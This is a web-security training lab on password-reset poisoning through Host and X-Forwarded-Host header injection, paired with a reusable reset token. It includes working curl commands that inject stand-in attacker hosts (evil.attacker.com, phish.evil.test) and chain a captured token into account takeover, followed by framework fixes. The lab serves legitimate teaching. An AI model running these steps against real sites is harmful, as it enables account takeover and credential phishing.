# Host-Header Injection Lab — Password-Reset Poisoning

**Module 11 · Advanced & Modern Web Attacks** (host-header injection half).
Covers **VULN-93** (host-header reset-link poisoning) and **VULN-28**
(predictable, reusable reset token).

| | |
|---|---|
| **Feature under test** | Password reset by email (F5) |
| **Endpoints** | `POST /api/v2/password/forgot`, `POST /api/v2/password/reset` |
| **Mapping** | OWASP **A05** Security Misconfiguration · **A07** Identification & Auth Failures · CWE-644 · WSTG-CONF-07 |
| **Tools** | Burp, `curl` |
| **Source** | `app/Http/Controllers/Api/V2/PasswordResetController.php` |

> **Requires this build.** The flow is new — if your lab instance predates it,
> redeploy before the session. Verify with:
> `curl -s -o /dev/null -w "%{http_code}" -X POST $TARGET/api/v2/password/forgot -d "uname=krishna"`
> — a **200** means it is live, a **404** means the instance is stale.

---

## The idea in one line

The bank builds your password-reset link from the `Host` header **you** sent,
so an attacker requesting a reset *for someone else* decides what hostname ends
up in that someone else's email.

```
Attacker ──POST /password/forgot (uname=victim, Host: evil.attacker.com)──▶ Bank
Bank ──"reset here: http://evil.attacker.com/reset?token=ABC"──▶ Victim's inbox
Victim ──clicks──▶ evil.attacker.com  (token ABC now in the attacker's logs)
Attacker ──POST /password/reset (token=ABC, new password)──▶ Bank  ✦ takeover
```

Nothing about the victim's account is leaked to the attacker directly — the
`forgot` response is deliberately generic. The whole attack rides on the link
that goes to the **victim**.

---

## Setup

```bash
# The lab target. Use your deployed instance, or a local container.
TARGET=http://10.10.0.31:8090        # or http://localhost:8090
```

Every command below is sent through Burp (`-x http://127.0.0.1:8080`) so you can
see the `Host` / `X-Forwarded-Host` header being tampered in the proxy history.
Drop the `-x` flag to run without Burp.

Because the lab mailer is the `log` driver, the "email" the victim receives is
written to the container log. **That log file is the victim's inbox** for the
exercise:

```bash
# tail the mailbox (run on the host serving the app)
docker compose exec app tail -f storage/logs/laravel.log
```

---

## Lab 11-A — The Host header controls the reset link

### A1 · via the `Host` header

```bash
curl -s -x http://127.0.0.1:8080 -X POST $TARGET/api/v2/password/forgot \
  -H "Host: evil.attacker.com" \
  -d "uname=krishna"
```

Response (identical for any username — no enumeration, no token):

```json
{"status":"ok","message":"If that account exists, a reset link has been emailed to it."}
```

Now read the victim's inbox:

```
    http://evil.attacker.com/reset?token=6ae9e52145421
```

The hostname is the one **you** chose, not the bank's.

### A2 · via `X-Forwarded-Host` (proxy-trusting deployments)

Many apps sit behind a reverse proxy and trust `X-Forwarded-Host`. This app does
too — and it wins over the real `Host`:

```bash
curl -s -x http://127.0.0.1:8080 -X POST $TARGET/api/v2/password/forgot \
  -H "Host: 10.10.0.31" \
  -H "X-Forwarded-Host: phish.evil.test" \
  -d "uname=krishna"
```

Inbox:

```
    http://phish.evil.test/reset?token=6ae9e521dfef3
```

> **In Burp:** do A1 by intercepting a normal "Forgot password?" request from the
> browser (`/forgot`) and rewriting the `Host:` line, or just send it from
> Repeater. The header rewrite is the entire exploit.

---

## Lab 11-B — Chain it into account takeover

Here the student plays both roles. In the real attack the victim clicks the
poisoned link and their browser hands the token to the attacker's server; in the
lab you read that same token from the mail log.

```bash
# 1. Attacker triggers a reset for the victim with a poisoned host.
curl -s -x http://127.0.0.1:8080 -X POST $TARGET/api/v2/password/forgot \
  -H "Host: evil.attacker.com" \
  -d "uname=krishna" >/dev/null

# 2. Capture the token the victim would have leaked (here: from the mail log).
#    -> grab the token= value from the link in storage/logs/laravel.log
TOKEN=6ae9e530e912b          # <-- paste the real one

# 3. Attacker replays it against the REAL endpoint to set a new password.
curl -s -x http://127.0.0.1:8080 -X POST $TARGET/api/v2/password/reset \
  -d "token=$TOKEN&pwd=hacked123"

# 4. The victim is locked out; the attacker is in.
curl -s -X POST $TARGET/api/v2/auth/login -d "uname=krishna&pwd=happy123$"   # 401
curl -s -X POST $TARGET/api/v2/auth/login -d "uname=krishna&pwd=hacked123"   # 200, logged in as krishna
```

Expected final results:

```json
{"status":"ok","message":"password reset for krishna"}
... old password -> 401 ...
{"status":"ok","username":"krishna"}
```

### Bonus (VULN-28) — the token is reusable and never expires

Replay the **same** token a second time with a different password; it still
works. A correct implementation would have burned the token on first use and
aged it out after a few minutes.

```bash
curl -s -x http://127.0.0.1:8080 -X POST $TARGET/api/v2/password/reset \
  -d "token=$TOKEN&pwd=hacked456"     # still 200 — single-use was never enforced
```

---

## What the student should take away

- **The `Host` header is attacker input.** It feels like infrastructure, so
  developers trust it for building absolute URLs, email links and cache keys.
  It is a request header like any other.
- **`X-Forwarded-Host` is worse** — apps trust it *because* a proxy "should" set
  it, without checking a proxy exists or that the value is on an allow-list.
- **Password-reset is the classic sink** because the dangerous URL is emailed to
  a *third party* (the victim), so the attacker never needs to see the response.
- The same trust bug also enables **web-cache poisoning** and **routing-based
  SSRF** when the reflected host reaches a cache key or an internal fetch.

---

## The fix

```php
// PasswordResetController::forgot() — build from a trusted origin, not the request.
$url = rtrim(config('app.url'), '/').'/reset?token='.$token;
```

and, at the framework edge, register a host allow-list so `getHttpHost()` can
never return an attacker value in the first place:

```php
// bootstrap/app.php
->withMiddleware(function (Middleware $middleware) {
    $middleware->trustHosts(at: ['bank.example.com']);
})
```

Token hardening (VULN-28) is a separate fix: use Laravel's `Password` broker,
which issues a cryptographically random, hashed, single-use, expiring token.

---

## Reset the lab

```bash
docker compose exec app php artisan migrate:fresh --seed --force
```
